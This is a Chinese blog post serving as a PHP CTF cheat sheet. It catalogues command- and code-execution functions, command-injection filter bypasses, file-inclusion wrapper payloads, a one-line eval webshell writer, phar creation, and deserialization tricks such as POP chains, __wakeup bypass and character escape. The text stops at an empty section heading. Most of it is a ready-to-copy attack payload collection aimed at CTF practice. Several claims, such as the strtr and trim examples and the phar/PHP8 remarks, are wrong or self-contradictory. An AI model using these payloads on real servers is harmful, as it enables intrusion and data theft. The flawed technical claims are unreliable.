---
title: "PHP CTF 常用函数速查手册：线下赛没网时，这本就是你的 php.net"
date: 2026-12-15 09:40:00 +0800
categories: [工具速查]
tags: [PHP, 速查手册, 命令执行, 代码执行, 伪协议, 反序列化, 无字母数字, CTF]
---

线下赛断网时最该有一份的 PHP 函数速查手册，按用途分 17 章，每个函数只讲三件事：长什么样、干什么、CTF 里怎么拿它打。开篇就是命令执行七函数对照（system/passthru/shell_exec/反引号/exec/popen/proc_open/pcntl_exec），标清回显、阻塞、返回值差异，再给黑名单卡住时的替换顺序；紧接着一整张命令拼接与过滤绕过速记表（; | || && %0a $IFS < > {} $PWD，以及 cat/flag/空格/斜杠/字母数字被过滤时各自的替代字符）。往下依次是代码执行、字符串、数组、类型比较（弱比较/强比较/绕过）、文件与目录、伪协议（php://filter、data://、file:// 等）、序列化和魔术方法、编码与哈希、正则、网络/系统/会话、无参 RCE、无字母数字、反射、disable_functions 绕过，每章都用表格 + 可复制代码示例把「函数签名 → 用法 → 实战 payload」讲透。文末还有一句话 payload 备查（命令执行、文件读写、反弹 shell）和三类手册救不了的情况说明。适合当 Web 方向 CTF 的随身底稿，按 Ctrl+F 直接查函数。
## 使用说明
线下赛没网，这本手册就是你的 php.net。
- 按用途分组，不是按字母。知道要干什么就翻对应章节，知道函数名就直接 `Ctrl+F`。
- 每个函数只写三件事：长什么样、干什么、CTF 里怎么拿它打。
- 环境差异标了 `PHP7` / `PHP8`，很多老绕过在 PHP8 已经死了，别照抄。
## 一、命令执行（RCE 第一梯队）
### 1.1 七个执行函数对照
| 函数 | 页面回显 | 阻塞 | 返回值 | 备注 |
| --- | --- | --- | --- | --- |
| `system($cmd)` | 有 | 是 | 最后一行 | 最常用，直接吐到页面 |
| `passthru($cmd)` | 有 | 是 | 无 | 二进制安全，输出原样 |
| `shell_exec($cmd)` | 有 | 是 | 全部输出字符串 | 等价反引号 |
| ``$cmd`` | 有 | 是 | 全部输出 | 反引号，常被忘掉 |
| `exec($cmd, $out, $ret)` | 无 | 是 | 最后一行 | 输出进 `$out` 数组，要 `print_r` 才有 |
| `popen($cmd, 'r')` | 无 | 是 | 文件指针 | 要配 `fread`/`fgets` 读 |
| `proc_open($cmd, $desc, $pipes)` | 无 | 是 | 进程资源 | 能控 stdin/stdout，最灵活 |
| `pcntl_exec($path, $args)` | 无 | 否 | - | 需 pcntl 扩展，执行后不返回 |
被黑名单卡住时，按这个顺序换：`system` → `passthru` → `shell_exec` → 反引号 → `popen` → `proc_open` → `pcntl_exec`。
`popen` / `proc_open` 的读法（没回显时用）：
```
$h = popen('ls /', 'r');
while (!feof($h)) { echo fread($h, 1024); }
pclose($h);
```
```
$p = proc_open('id', [1 => ['pipe','w'], 2 => ['pipe','w']], $pipes_);
echo stream_get_contents($pipes_[1]);
```
### 1.2 命令拼接与绕过分隔符
| 符号 | 作用 |
| --- | --- |
| `;` | 顺序执行 |
| `\|` | 管道，前一个的输出给后一个 |
| `\|\|` | 前面失败才执行后面 |
| `&&` | 前面成功才执行后面 |
| `&` | 后台执行 |
| `%0a` | 换行，等价 `;` |
| `$IFS` / `${IFS}` | 空格替代（空格被过滤时） |
| `<` `>` | 重定向绕过空格：`cat<flag.php` |
| `{cat,flag.php}` | 花括号展开，绕过空格 |
| `$@` / `$*` | 空变量，插在关键字中间绕过：`cat$@flag.php` |
常见过滤绕过速记：
- 过滤 `cat`：换 `tac`、`more`、`less`、`head`、`tail`、`nl`、`od`、`sort`、`rev`、`paste`、`strings`、`base64`、`xxd`
- 过滤 `flag`：`f*`、`fla?`、`f[a-z]ag`、`fl''ag`、`fl""ag`、`fl\ag`
- 过滤空格：`$IFS`、`${IFS}`、`$IFS$9`、`<`、`%09`
- 过滤 `/`：用 `$PWD` 拼、`cd ..` 跳、`${PATH:0:1}` 取斜杠
- 过滤字母数字：见第十三章「无字母数字」
- 无回显：先 `>1.txt` 写文件再读，或 `curl` 外带，或 `ping \`whoamispan`.dnslog`
### 1.3 命令执行不等于代码执行
`system('ls')` 走的是 shell；`eval('phpinfo();')` 走的是 PHP 解析器。前者被 `disable_functions` 关掉时，后者可能还活着，反之亦然。两个都要试。
## 二、代码执行（RCE 第二梯队）
### 2.1 直接执行字符串
| 函数 | 说明 |
| --- | --- |
| `eval($code)` | PHP 代码，必须带分号，无返回值 |
| `assert($code)` | PHP7 前可执行字符串；PHP7 起字符串不再执行；PHP8 完全无效 |
| `create_function('$a', 'code')` | PHP7.2 弃用、PHP8 移除 |
| `preg_replace('/x/e', $code, $s)` | `/e` 修饰符，PHP7 移除 |
| `mb_ereg_replace('.*', $code, 'x', 'e')` | 同上，PHP7 移除 |
### 2.2 回调型（最常考，也最容易被忽略）
只要第一个参数能塞字符串、又是个回调，就等于 `eval`。逐个记：
| 函数 | 写法 |
| --- | --- |
| `call_user_func` | `call_user_func('system', 'id')` |
| `call_user_func_array` | `call_user_func_array('system', ['id'])` |
| `array_map` | `array_map('system', ['id'])` |
| `array_filter` | `array_filter(['id'], 'system')` |
| `array_walk` | `array_walk($a, 'system')` |
| `array_reduce` | `array_reduce(['id'], 'system')`（回调收 2 参，会报错但常能执行） |
| `usort` / `uasort` / `uksort` | `usort($a, 'system')` |
| `preg_replace_callback` | `preg_replace_callback('/.*/', 'system', 'id')` |
| `ob_start` | `ob_start('system'); echo 'id';`（要有输出才触发） |
| `register_shutdown_function` | `register_shutdown_function('system', 'id')` |
| `register_tick_function` | 需 `declare(ticks=1)` |
| `forward_static_call` | `forward_static_call('system', 'id')` |
| `ReflectionFunction` | `(new ReflectionFunction('system'))->invoke('id')` |
| `filter_var` | 带 `FILTER_CALLBACK` 选项时 |
一句话 payload（CTF 常见形态）：
```
<?php call_user_func($_GET['f'], $_GET['a']); ?>
```
访问 `?f=system&a=ls` 就是命令执行。这类题的突破口永远是「用户可控的参数被当成函数名或回调」。
### 2.3 文件包含（本质也是代码执行）
| 函数 | 包含失败时 |
| --- | --- |
| `include` | Warning，继续执行 |
| `include_once` | 同上，重复包含不执行 |
| `require` | Fatal error，中断 |
| `require_once` | 同上 |
包含的利用面全在伪协议上，见第六章。记住一条：`include($_GET['f'])` 只要 `allow_url_include=On` 就能 `?f=data://text/plain,<?php phpinfo();?>`；关了就只能读本地文件或 `php://filter`。
### 2.4 变量函数 / 可变函数
```
$f = 'system'; $f('id');          // 变量函数
$_GET['a']($_GET['b']);           // 直接调，CTF 常见一句话
"system"("id");                   // 字符串直接调用
```
配合 `create_function` 或 `assert` 的老题里，`$_GET['a']` 常常就是这么裸奔的。
## 三、字符串函数
### 3.1 替换与截取
| 函数 | 签名要点 | CTF 用法 |
| --- | --- | --- |
| `str_replace` | `(search, replace, subject, &$count)` | 参数顺序反了 = 白给；过滤空字符串可被双写绕过（`pphphp` → `php`） |
| `str_ireplace` | 同上，忽略大小写 | 与 `str_replace` 一样是"过滤"而非"拦截" |
| `substr` | `(s, start, len)`，len 可负 | PHP8 起越界返回 `""` 而非 `false` |
| `substr_count` | 计子串出现次数 | 逻辑题：要求某个字符出现 N 次 |
| `strpos` / `stripos` | 首次出现位置 | 返回 0 和 false 的坑：`strpos(...) == false` 用 `==` 判断会被 `0` 骗 |
| `strrpos` | 最后一次位置 |  |
| `strstr` / `stristr` | 从首次出现截到结尾 | 第三个参数 true 则返回前面部分 |
| `strrchr` | 从最后一次出现截到结尾 | 常用来取扩展名 |
| `strpbrk` | 从任一字符首次出现处截取 |  |
| `strtr` | `(s, from, to)` 或 `(s, array)` | 一次性扫描、不重叠替换，和 `str_replace` 的循环替换不同，绕过过滤器时很好用 |
| `substr_replace` | 替换指定位置 |  |
| `str_pad` | `(s, len, pad, 类型)` | 补位构造固定长度，L/R/BOTH |
`str_replace` 与 `strtr` 的差别（绕过 WAF 的关键）：
```
str_replace('ab', 'x', 'aab');  // 从头扫，位置1匹配到 ab → 结果 'ax'
strtr('aab', 'ab', 'x');        // 按字符映射：a→x，b 无对应 → 删除，结果 'xx'
```
### 3.2 比较（弱类型重灾区）
| 函数 | 坑 |
| --- | --- |
| `strcmp($a, $b)` | 传数组：PHP7 返回 NULL → `if(!strcmp(...))` 绕过；PHP8 抛 TypeError |
| `strcasecmp` | 同上，忽略大小写 |
| `strncmp($a,$b,$n)` | 只比前 n 位，构造相同前缀即可 |
| `strnatcmp` / `strcoll` | 自然排序比较 |
| `substr_compare` |  |
| `str_word_count` | 数单词，常用于奇怪的逻辑题 |
`strcmp` 数组绕过写法：
```
?a[]=1&b[]=2
```
`strcmp(array, array)` 在 PHP7 里返回 `NULL`，`NULL == 0` 为真，所以 `!strcmp()` 恒成立。PHP8 环境这条废掉。
### 3.3 大小写、修剪、反转
| 函数 | 作用 |
| --- | --- |
| `strtolower` / `strtoupper` | 全转小/大写（只认 ASCII） |
| `ucfirst` / `lcfirst` | 首字母 |
| `ucwords` | 每个单词首字母 |
| `trim` / `ltrim` / `rtrim`(`chop`) | 默认去 ` \t\n\r\0\x0B`，可自定义字符集 |
| `strrev` | 反转字符串 |
| `str_repeat` | 重复 N 次，构造长串触发 PCRE 回溯 |
| `str_shuffle` | 随机打乱 |
| `wordwrap` | 按宽度折行 |
| `nl2br` | 换行转 |
| `chunk_split` | 按长度插入分隔符 |
`trim` 的坑：`trim($s, '0..9')` 会按字符集删，不是按前缀删。传 `trim('0x123')` 得到 `x123`。
### 3.4 转义与 HTML
| 函数 | 说明 |
| --- | --- |
| `addslashes` | 转义 `'` `"` `\` NUL |
| `stripslashes` | 反向 |
| `htmlspecialchars($s, $flags, $enc, $double)` | 转 `& < > "` 和 `'`（需 `ENT_QUOTES`） |
| `htmlentities` | 转所有有实体的字符 |
| `html_entity_decode` | 反向，XSS 里常用来还原 |
| `strip_tags` | 去标签（可带白名单 `strip_tags($s, '<a>')`） |
| `urlencode` / `urldecode` | 空格→`+` |
| `rawurlencode` / `rawurldecode` | 空格→`%20`，符合 RFC 3986 |
| `quotemeta` | 转义 `. \ + * ? [ ^ ] ( $ )` |
`addslashes` 绕过的经典组合是宽字节 `%df'`（GBK 环境）和 `str_replace` 二次转义。
### 3.5 拆分、连接、格式化
| 函数 | 说明 |
| --- | --- |
| `explode($sep, $s, $limit)` | 拆成数组，limit 可负 |
| `implode` / `join` | 数组拼字符串 |
| `str_split($s, $len)` | 定长切块 |
| `sprintf($fmt, ...)` | %c 可以按 ASCII 码造字符，是无字母数字构造的常用手段 |
| `vsprintf` | 参数传数组 |
| `printf` | 直接输出 |
| `number_format` | 千分位；`number_format('1e2')` 有惊喜 |
| `bin2hex` / `hex2bin` | 二进制↔十六进制，构造 payload 常用 |
| `ord` / `chr` | 单字符↔ASCII 码 |
| `str_contains` / `str_starts_with` / `str_ends_with` | PHP8 新增，注意老环境没有 |
| `similar_text` / `levenshtein` | 相似度/编辑距离 |
| `soundex` / `metaphone` | 发音编码，偶尔出现在"哈希"类怪题 |
| `count_chars` | 统计字符出现次数 |
`sprintf` 造字符（无字母数字时有用）：
```
sprintf('%c%c%c%c', 115, 121, 115, 116);  // 得到 system
```
### 3.6 字符集相关
`mb_*` 系列在多字节环境才存在，CTF 里关注三个：
| 函数 | 用法 |
| --- | --- |
| `mb_substr` / `mb_strlen` | 中文按字符算，不是按字节 |
| `mb_convert_encoding` | 编码转换，配合 `iconv` 做 filter 链 |
| `iconv($from, $to, $s)` | 编码转换，`iconv('UTF-8','GBK',...)` 产生宽字节 |
`iconv` 转换失败会 Warning 并截断，这个特性在生成 payload 的 filter 链里被大量使用。
## 四、数组函数
### 4.1 回调类（代码执行的另一个入口）
| 函数 | 签名 | 触发方式 |
| --- | --- | --- |
| `array_map` | `(cb, arr1, arr2...)` | 对每个元素调 cb，cb 收元素值 |
| `array_filter` | `(arr, cb, mode)` | 不传 cb 会过滤掉 `0`/`''`/`null`/`false` |
| `array_walk` | `(arr, cb, extra)` | cb 收 `(&$value, $key)`，第一个参数是引用 |
| `array_reduce` | `(arr, cb, init)` | cb 收 `($carry, $item)` |
| `array_udiff` / `array_uintersect` | 带回调的差集/交集 |  |
| `usort` / `uasort` / `uksort` | `(arr, cb)` | 排序回调 |
只要 cb 位置可控，就是 `system` 的入口：
```
array_map('system', ['id']);
array_filter(['id'], 'system');
usort($arr, 'system');
```
`array_walk` 有个坑：第一个参数必须是变量（引用传参），传字面量会报错。
### 4.2 取值、键值、判断
| 函数 | 说明 | CTF 点 |
| --- | --- | --- |
| `array_keys` / `array_values` | 取键/取值 |  |
| `array_flip` | 键值互换 | 把值变成键，之后 `isset` 判断会绕过 |
| `array_search($needle, $haystack)` | 找值返键 | 默认弱比较：`array_search('1', [0])` 能命中 |
| `in_array($needle, $haystack, $strict)` | 是否在数组里 | 不传 `true` 就是弱比较，`in_array('1abc', [1])` 在 PHP7 为真 |
| `array_key_exists` / `key_exists` | 键是否存在 | `null` 值也算存在，`isset` 不算 |
| `array_column` | 取某一列 |  |
| `array_combine` | 两个数组合成键值 |  |
| `array_count_values` | 统计值出现次数 |  |
| `array_sum` / `array_product` | 求和/求积 |  |
| `array_unique` | 去重 |  |
| `array_intersect` / `array_diff` | 交集/差集（比较值） |  |
| `array_diff_key` / `array_intersect_key` | 比较键 |  |
| `count` / `sizeof` | 元素个数 | PHP7 传标量返回 1，PHP8 抛 TypeError |
| `array_is_list` | PHP8.1 |  |
### 4.3 增删、切片、排序
| 函数 | 说明 |
| --- | --- |
| `array_push` / `array_pop` | 尾部进出 |
| `array_shift` / `array_unshift` | 头部进出 |
| `array_slice($a, $off, $len, $preserve)` | 切片，不动原数组 |
| `array_splice($a, $off, $len, $repl)` | 剪切，动原数组 |
| `array_merge` | 合并，字符串键覆盖、数字键重排 |
| `array_merge_recursive` | 递归合并，重复键变数组 |
| `array_pad` / `array_fill` / `array_fill_keys` | 填充 |
| `array_chunk` | 分块 |
| `array_reverse` | 反转 |
| `range($a, $b, $step)` | 生成序列，`range('a','z')` 造字母表 |
| `array_rand` / `shuffle` | 随机 |
| `sort` / `rsort` / `asort` / `arsort` / `ksort` / `krsort` | 排序，全部原地改数组 |
| `current` / `next` / `prev` / `reset` / `end` / `key` | 内部指针 |
| `each` | PHP8 移除 |
`array_merge` 的坑：数字键会被重新编号，字符串键会覆盖。做题时"合并后索引变了"经常是这原因。
### 4.4 变量覆盖（重点）
| 函数 | 危害 |
| --- | --- |
| `extract($arr)` | 数组键变变量名，`extract($_GET)` 直接覆盖一切局部变量 |
| `parse_str($str, &$out)` | 不传第二个参数时（PHP7.2 前）直接写入当前作用域 |
| `import_request_variables` | 已移除 |
| `$$key` | 变量变量，`foreach($_GET as $k=>$v) $$k=$v;` 等价 extract |
| `$GLOBALS['x']` | 超全局，任何地方可改 |
`extract` 的默认行为是 `EXTR_OVERWRITE`，会覆盖已有变量。防护写法是 `extract($arr, EXTR_SKIP)`。
经典题：
```
<?php
foreach ($_GET as $k => $v) { $$k = $v; }
if ($flag === 'yes') { echo $FLAG; }
```
访问 `?flag=yes` 就直接进了分支。这类题叫"变量覆盖"，搜这三个字能翻到你自己的旧笔记。
## 五、类型判断与弱比较（CTF 最高频）
### 5.1 类型相关函数
| 函数 | 注意 |
| --- | --- |
| `isset($x)` | `null` 视为未设置；可传多个，全非 null 才 true |
| `empty($x)` | `0`、`'0'`、`''`、`null`、`false`、`[]`、`0.0` 全算空 |
| `is_numeric($x)` | `'1e2'` true、`' 12'` true、`'0x1A'` false（PHP7+）、`'12abc'` false |
| `is_int` / `is_string` / `is_array` / `is_object` / `is_bool` / `is_null` |  |
| `is_callable` | 判断能不能当函数调，`'system'` 为 true |
| `intval($x, $base)` | 见下表 |
| `floatval` / `strval` / `boolval` |  |
| `gettype` / `settype` |  |
| `get_class` / `get_parent_class` |  |
| `function_exists` / `class_exists` / `method_exists` / `property_exists` | 常用于"找还能用的函数" |
| `get_defined_functions` / `get_declared_classes` / `get_defined_vars` | 探测信息 |
### 5.2 intval 转换规则（背下来）
| 输入 | 结果 | 说明 |
| --- | --- | --- |
| `intval('0123')` | 123 | 十进制，不认前导 0 为八进制 |
| `intval('0x1A')` | 0 | 默认 base 10 不认 0x |
| `intval('0x1A', 16)` | 26 | 显式指定才认 |
| `intval('1e2')` | 100 | PHP7 起支持科学计数 |
| `intval('1.9')` | 1 | 截断不四舍五入 |
| `intval('12abc')` | 12 | 从头解析到非法字符 |
| `intval(' 12')` | 12 | 前导空白忽略 |
| `intval(true)` | 1 |  |
| `intval([])` | 0 |  |
| `intval([1,2])` | 1 | 空数组 0，非空 1 |
| `intval('9999999999999999999')` | 9223372036854775807 | 溢出夹到 INT_MAX |
溢出绕过：`?num=9999999999999999999` 让 `intval` 变成 `PHP_INT_MAX`，再配合 `>` 判断。
### 5.3 弱比较 `==` 规则表
| 比较 | PHP7 | PHP8 |
| --- | --- | --- |
| `'0e123' == '0e456'` | true | true（两边都是数字串，按浮点比） |
| `'abc' == 0` | true | false |
| `'' == 0` | true | false |
| `'1abc' == 1` | true | false |
| `null == 0` / `null == ''` / `null == false` / `null == []` | true | true |
| `[] == false` | true | true |
| `'1' == '01'` | true | true |
| `'10' == '1e1'` | true | true |
关键结论：`0e` 型 magic hash 绕过在 PHP8 依然有效（因为两边都是纯数字字符串），但 `"abc" == 0` 这种类型混淆在 PHP8 已经死了。做题先看 `phpinfo` 的版本。
### 5.4 数组绕过比较
| 手法 | 场景 |
| --- | --- |
| `md5([$x]) == md5([$y])` | 两者都返回 `null`，`null == null` 为真 |
| `strcmp([], [])` | PHP7 返回 `null`，`!strcmp` 绕过 |
| `sha1([]) === sha1([])` | 全等也成立（都是 null） |
| `in_array('x', [0])` | 弱比较命中 |
PHP8 提醒：`md5(array)`、`sha1(array)`、`strcmp(array, ...)`、`strlen(array)` 全部抛 `TypeError`，所以数组绕趴在 PHP8 基本失效。PHP8 里能吃的只有 `null` 比较、`0e` 碰撞、`intval` 溢出这几条。
### 5.5 科学计数与特殊值
- `'1e2' == '100'` → true
- `'0e1' == '0e999'` → true
- `'INF'`、`'NAN'`：PHP 里 `is_numeric('INF')` 为 false，但 `(float)'INF'` 是 INF，某些比较会翻车
- `'1 '`（尾部空格）在 PHP8 的 `is_numeric` 返回 true，`==` 比较时被截断
### 5.6 超全局变量速查
| 变量 | 内容 |
| --- | --- |
| `$_GET` / `$_POST` / `$_COOKIE` | 请求参数 |
| `$_REQUEST` | 默认含 GET/POST/COOKIE（受 `request_order` 影响） |
| `$_FILES` | 上传文件信息 |
| `$_SERVER` | `HTTP_*` 头、`REMOTE_ADDR`、`QUERY_STRING`、`REQUEST_URI`、`PHP_SELF` |
| `$_SESSION` | 会话 |
| `$_ENV` | 环境变量（受 `variables_order` 影响） |
| `$GLOBALS` | 所有全局变量 |
| `php://input` | 原始 POST body，不受 enctype 影响 |
## 六、文件与目录
### 6.1 读文件
| 函数 | 说明 |
| --- | --- |
| `file_get_contents($f)` | 一把读完返回字符串，最常用；支持 URL 和伪协议 |
| `file($f)` | 按行读成数组，`FILE_IGNORE_NEW_LINES` 可去换行 |
| `readfile($f)` | 直接输出到缓冲区，返回字节数 |
| `fopen` + `fread`/`fgets`/`fgetss` | 按句柄读，`fgets` 读一行 |
| `fpassthru($h)` | 把剩余内容全吐出来 |
| `highlight_file($f)` / `show_source($f)` | 带语法高亮打印源码，做源码泄露题直接用 |
| `php_strip_whitespace($f)` | 去注释和空白后返回源码 |
| `file_exists` / `is_file` / `is_readable` | 探测 |
| `filesize` / `filemtime` | 元信息，可用于盲注判断 |
| `parse_ini_file($f)` | 解析 ini，能读 `.user.ini` |
`highlight_file` 是被 `disable_functions` 关掉后最常被想起的替代品，因为它的效果等价于 `cat 源码`。
### 6.2 写文件
| 函数 | 说明 |
| --- | --- |
| `file_put_contents($f, $data, $flags)` | `FILE_APPEND` 追加，`LOCK_EX` 加锁 |
| `fopen($f, 'w')` + `fwrite` / `fputs` |  |
| `fputs($h, $s)` | `fwrite` 别名 |
| `copy($src, $dst)` | 复制，也可用于远程下载 |
| `rename` / `unlink` / `mkdir` / `rmdir` / `chmod` | 常规文件操作 |
| `move_uploaded_file($tmp, $dst)` | 上传专用，会检查是否真上传文件 |
| `tempnam($dir, $prefix)` / `tmpfile()` | 临时文件 |
| `touch` | 改时间戳 |
写 shell 的标准姿势：
```
<?php file_put_contents('shell.php', '<?php @eval($_POST[1]);?>'); ?>
```
### 6.3 目录遍历
| 函数 | 说明 |
| --- | --- |
| `scandir($dir)` | 返回数组，含 `.` 和 `..` |
| `glob($pat)` | 按通配符匹配，`glob('*')`、`glob('/f*')` |
| `opendir` / `readdir` / `closedir` | 句柄式遍历 |
| `dir()` | 面向对象式 |
| `FilesystemIterator` / `DirectoryIterator` / `GlobIterator` | SPL 方式，原生类利用时常用 |
| `getcwd` / `chdir` / `dirname` / `basename` / `pathinfo` / `realpath` | 路径处理 |
`glob` 在无参数 RCE 里的地位极高，因为 `glob(glob(...))` 能拼出任意字符串（配合 `chr`/`current`）。
### 6.4 上传相关判断
| 函数 | 用途 |
| --- | --- |
| `is_uploaded_file($tmp)` | 是否是 HTTP 上传来的文件 |
| `move_uploaded_file` | 落地 |
| `getimagesize($f)` | 取图片尺寸，非图片返回 false，图片马检测标配 |
| `exif_imagetype($f)` | 按魔术字节判断类型，需 exif 扩展 |
| `finfo_file` / `finfo_open` | MIME 检测，比 `mime_content_type` 可靠 |
| `mime_content_type($f)` | 老式 MIME 检测，需 fileinfo 扩展 |
| `pathinfo($f, PATHINFO_EXTENSION)` | 取扩展名 |
| `in_array` / `preg_match` 组合 | 黑名单校验，绕过点全在这里 |
绕过方向：双写（`pphphp`）、大小写（`PhP`）、`.php5/.phtml/.phar`、`%00` 截断（PHP 5.3 前）、`.htaccess` 解析、`::$DATA`（Windows）、末尾点/空格（Windows）。
## 七、伪协议（文件包含的核心）
### 7.1 协议对照表
| 协议 | 用法 | 前提 |
| --- | --- | --- |
| `file://` | `file:///etc/passwd` | 无 |
| `php://filter` | 读写时做编解码 | 无 |
| `php://input` | 读原始 POST body | `allow_url_include=On` 才能 include |
| `data://` | `data://text/plain,<?php ...?>` 或 `;base64,` | `allow_url_include=On` |
| `phar://` | 触发 phar 反序列化 | 无 |
| `zip://` | 读压缩包内文件 | 无，需 `#` 分隔 |
| `compress.zlib://` | 读 gz 文件 | zlib 扩展 |
| `compress.bzip2://` | 读 bz2 | bz2 扩展 |
| `expect://` | 直接执行命令 | 需 expect 扩展 |
| `glob://` | 列目录 | 无 |
| `http://` / `https://` | 远程包含 | `allow_url_include=On` |
### 7.2 php://filter 的四种玩法
一、读源码（最常用）
```
?f=php://filter/read=convert.base64-encode/resource=flag.php
```
不加 `read=` 省略也行：`php://filter/convert.base64-encode/resource=index.php`。
二、绕过关键字过滤
```
?f=pHp://FilTer/convert.base64-encode/resource=flag.php
?f=php://filter/convert.base64-encode|convert.base64-encode/resource=flag.php
```
协议名和过滤器名都大小写不敏感、可以多层串联。
三、写文件（把 payload 藏进 base64 字符集）
```
include($_GET['f']);   // f=php://filter/write=convert.base64-decode/resource=shell.php
```
请求体里放 `<?php @eval(...);?>` 的 base64 形式。要点：`convert.base64-decode` 会忽略所有非 base64 字符，所以 PHP 标签的 `<` `?` 会被吃掉，必须用"字符集内"的写法（正统做法是 `PD9waHAg...` 直接倒进去，但写进去后是解码结果的字节，不是源码；所以这条路只适合把 shell 写进可解析位置）。
四、iconv 链生成任意内容
```
php://filter/convert.iconv.UTF8.CSISO2022KR|convert.base64-encode|convert.iconv.UTF8.UTF7|...|convert.base64-decode/resource=shell.php
```
这是著名的「filter 链免杀写 shell」，链子很长，线下赛记不住就用现成脚本生成，别手打。
### 7.3 data:// 与 input://
```
?f=data://text/plain,<?php system('id');?>
?f=data://text/plain;base64,PD9waHAgc3lzdGVtKCdpZCcpOz8+
POST body: <?php system('id');?>   →  ?f=php://input
```
`data://` 里如果有 `+`，URL 要编码成 `%2B`。
### 7.4 phar:// 的触发点
`phar://` 不需要 `include`，任何文件操作函数都会触发 phar 元数据反序列化：
`file_exists`、`filesize`、`is_dir`、`file_get_contents`、`getimagesize`、`fopen`、`unlink`、`copy`、`filemtime`、`stat`、`md5_file`…
这决定了 phar 题的形态：上传一张"图片"，然后让某个文件函数去读它，序列化就在那一刻发生。
## 八、序列化与反序列化
### 8.1 四个函数
| 函数 | 说明 |
| --- | --- |
| `serialize($v)` | 对象/数组 → 字符串 |
| `unserialize($s)` | 字符串 → 对象，漏洞入口 |
| `json_encode` / `json_decode` | JSON，注意 `json_decode` 第二参数为 true 才是数组 |
| `var_export` | 导出合法 PHP 代码，配 `__set_state` 用 |
序列化格式速记：
```
O:4:"Test":2:{s:3:"cmd";s:2:"id";s:4:"name";s:1:"a";}
a:2:{i:0;s:1:"a";i:1;s:1:"b";}
s:5:"hello";
i:123;  d:1.5;  b:1;  N;
```
- `O:` 对象，后面是类名长度和属性个数
- `s:` 字符串，长度是字节数（中文一个字 3 字节）
- 私有属性名带 `\0类名\0属性`，受保护属性带 `\0*\0属性`，长度要把 `\0` 算进去
大写 `S` 的花招：
```
S:5:"\61\62\63\64\65";
```
`S`（大写）里可以用 `\xx` 十六进制转义，等价于 `s:5:"abcde"`。可以绕过针对字符的黑名单过滤，做 UTF-8 过滤绕过时第一个想到它。
### 8.2 魔术方法触发时机（POP 链的骨架）
| 方法 | 什么时候被调 |
| --- | --- |
| `__construct` | `new` 时 |
| `__destruct` | 对象销毁（脚本结束、`unset`、被覆盖） |
| `__toString` | 对象被当字符串用（echo、拼接、`strlen`、比较） |
| `__invoke` | 对象被当函数调 `$obj()` |
| `__call` | 调不存在的实例方法 |
| `__callStatic` | 调不存在的静态方法 |
| `__get` | 读不存在/不可见属性 |
| `__set` | 写不存在/不可见属性 |
| `__isset` / `__unset` | `isset`/`unset` 不可见属性 |
| `__sleep` | `serialize` 时 |
| `__wakeup` | `unserialize` 时（早于属性赋值完成？不，赋值先完成） |
| `__serialize` / `__unserialize` | PHP7.4+ 优先于 `__sleep`/`__wakeup` |
| `__clone` | `clone` 时 |
| `__debugInfo` | `var_dump` 时 |
| `__set_state` | `var_export` 的产物被 `eval` 时 |
| `__destruct` 里 `echo $this->x` | 触发另一个对象的 `__toString` |
POP 链的构造逻辑就一句话：从入口魔术方法开始，找它里面能控制的对象属性，一路跳到危险函数（`system`/`eval`/`file_put_contents`/`call_user_func`）。
### 8.3 `__wakeup` 绕过
属性数不一致（CVE-2016-7124）：
```
O:4:"Test":3:{s:3:"cmd";s:2:"id";}
```
声明 3 个属性但实际只给 1 个，PHP 会跳过 `__wakeup` 直接赋值。较新版本（PHP 7.4.25+ / 8.0.11+）已修复，老靶场照打。
其它绕过方向：
- 用 `C:` 序列化格式调 `Serializable::unserialize()`，不走 `__wakeup`
- `__unserialize` 存在时优先于 `__wakeup`
- 私有属性名前加 `\0` 造成长度不符（会直接失败，慎用）
### 8.4 原生类利用（不用自己写 gadget）
| 类 | 用法 |
| --- | --- |
| `SoapClient` | SSRF + CRLF：`new SoapClient(null, ['location'=>'http://x','uri'=>'http://x','user_agent'=>"a\r\n".$payload])`，需 soap 扩展 |
| `SplFileObject` | 任意文件读：`new SplFileObject('/flag')`，被当字符串时返回第一行 |
| `DirectoryIterator` | 列目录：`new DirectoryIterator('/')`，转字符串得文件名 |
| `FilesystemIterator` / `GlobIterator` | 同上，Glob 可带通配符 |
| `Error` / `Exception` | XSS：`new Error("<script>alert(1)</script>")`，`__toString` 会带出 message |
| `SimpleXMLElement` | XXE：`new SimpleXMLElement($xml, LIBXML_NOENT)` |
| `ReflectionFunction` | 调任意函数 |
| `finfo` / `PharData` | 偶尔出现 |
`SplFileObject` 读多行的技巧：反序列化时只能拿到第一行，要读全部得配合 `foreach` 或直接 `highlight_file`。
### 8.5 phar 反序列化
生成 phar（本地 PHP 要 `phar.readonly=0`）：
```
<?php
class A { public $cmd = 'id'; }
@unlink('a.phar');
$p = new Phar('a.phar');
$p->startBuffering();
$p->addFromString('a.txt', 'test');
$p->setStub("<?php __HALT_COMPILER(); ?>");
$p->setMetadata(new A());     // 这里就是会被反序列化的内容
$p->stopBuffering();
```
改扩展名成 `.jpg` / `.gif` 就能过上传检测（phar 头部是 `__HALT_COMPILER();`，不校验扩展名）。运行时用 `phar://a.jpg/a.txt` 触发。
PHP8 起 phar 元数据不再自动反序列化？不，PHP8.0 起 `phar://` 仍需显式触发，但 `setMetadata` 的行为没变。真正变的是 PHP8 移除了一些自动反序列化点。保守说法：PHP8 下 phar 反序列化仍需目标代码存在可控的文件操作函数。
### 8.6 字符逃逸
原理：过滤函数把关键字变长或变短，导致序列化字符串里声明长度和实际长度不符，从而把后面的引号"吃"进去或"吐"出来。
```
<?php
$s = str_replace('x', 'yy', $_GET['a']);   // 每个 x 变长 1
$obj = unserialize($s);
```
payload 思路：payload 里放 N 个 `x`，让字符串长度虚增 N 字节，正好吞掉后面 `";s:...` 的部分，把受控内容接到下一个属性上。
反向（变短）同理：`str_replace('yy','x')` 会让长度声明偏大，吃掉后面的引号。
写这类 payload 的固定动作：
- 先写目标序列化串，数出每个字段长度
- 算出溢出字节数 = 替换次数 × 长度差
- 在可控字符串里补齐 `x` 或填充字符，让被吞掉的部分正好是 `";s:...";` 这段
- 本地 `php -r` 跑一遍验证
### 8.7 session 反序列化
三种引擎格式不同：
| `session.serialize_handler` | 格式 |
| --- | --- |
| `php` | `键名\|序列化值` |
| `php_binary` | 长度字节 + 键名 + 序列化值 |
| `php_serialize` | 整体当成一个数组序列化 |
`php` 引擎下，如果键名里能塞 `|`，后面的内容会被当序列化值解析 → 任意反序列化。条件是 `session.upload_progress` 可控或能写 session 文件。
`session.upload_progress.name` 的经典利用：构造 `PHP_SESSION_UPLOAD_PROGRESS` 字段，让 session 文件里出现可控内容，再配合 LFI 包含。
## 九、编码、哈希、压缩、加密
### 9.1 编码转换
